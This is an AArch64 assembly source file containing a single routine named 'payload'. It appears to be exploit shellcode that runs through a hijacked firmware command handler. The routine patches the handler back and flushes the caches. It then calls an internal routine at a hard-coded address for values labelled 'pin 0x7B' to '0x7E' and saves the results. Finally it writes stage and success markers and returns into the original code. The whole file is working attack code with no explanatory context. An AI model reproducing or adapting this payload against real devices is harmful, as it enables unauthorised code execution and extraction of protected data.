.section .text
.global payload
payload:
    /* restore the op 0x66 handler */
    movz x11, #0x02D0
    movk x11, #0x1FCF, lsl #16
    movk x11, #0x4, lsl #32
    movz w12, #0x03E4
    movk w12, #0xAA00, lsl #16
    str  w12, [x11]
    dsb  sy
    ic   iallu
    dsb  sy
    isb

    /* stage 1 */
    movz x9, #0x02C0
    movk x9, #0x1FCF, lsl #16
    movk x9, #0x4, lsl #32
    movz w10, #0x1111
    movk w10, #0x1111, lsl #16
    str  w10, [x9]

    /* save handler x0/x30 */
    movz x9, #0x0220
    movk x9, #0x1FCF, lsl #16
    movk x9, #0x4, lsl #32
    str  x0, [x9]
    str  x30, [x9, #8]

    /* pin 0x7B */
    mov  w0, #0x7B
    movz x11, #0xF200
    movk x11, #0xD5DF, lsl #16
    movk x11, #0x1, lsl #32
    blr  x11
    movz x9, #0x0200
    movk x9, #0x1FCF, lsl #16
    movk x9, #0x4, lsl #32
    str  w0, [x9]

    /* pin 0x7C */
    mov  w0, #0x7C
    movz x11, #0xF200
    movk x11, #0xD5DF, lsl #16
    movk x11, #0x1, lsl #32
    blr  x11
    movz x9, #0x0200
    movk x9, #0x1FCF, lsl #16
    movk x9, #0x4, lsl #32
    str  w0, [x9, #4]

    /* pin 0x7D */
    mov  w0, #0x7D
    movz x11, #0xF200
    movk x11, #0xD5DF, lsl #16
    movk x11, #0x1, lsl #32
    blr  x11
    movz x9, #0x0200
    movk x9, #0x1FCF, lsl #16
    movk x9, #0x4, lsl #32
    str  w0, [x9, #8]

    /* pin 0x7E */
    mov  w0, #0x7E
    movz x11, #0xF200
    movk x11, #0xD5DF, lsl #16
    movk x11, #0x1, lsl #32
    blr  x11
    movz x9, #0x0200
    movk x9, #0x1FCF, lsl #16
    movk x9, #0x4, lsl #32
    str  w0, [x9, #12]

    /* stage 2 and success */
    movz x9, #0x02C4
    movk x9, #0x1FCF, lsl #16
    movk x9, #0x4, lsl #32
    movz w10, #0x2222
    movk w10, #0x2222, lsl #16
    str  w10, [x9]
    movz x9, #0x02C8
    movk x9, #0x1FCF, lsl #16
    movk x9, #0x4, lsl #32
    movz w10, #0x5A5A
    movk w10, #0xC0DE, lsl #16
    str  w10, [x9]

    /* restore handler x0/x30 */
    movz x9, #0x0220
    movk x9, #0x1FCF, lsl #16
    movk x9, #0x4, lsl #32
    ldr  x0, [x9]
    ldr  x30, [x9, #8]

    /* stage 3 */
    movz x9, #0x02CC
    movk x9, #0x1FCF, lsl #16
    movk x9, #0x4, lsl #32
    movz w10, #0x3333
    movk w10, #0x3333, lsl #16
    str  w10, [x9]
    dsb  sy

    mov  x4, x0
    movz x11, #0x02D4
    movk x11, #0x1FCF, lsl #16
    movk x11, #0x1, lsl #32
    br   x11
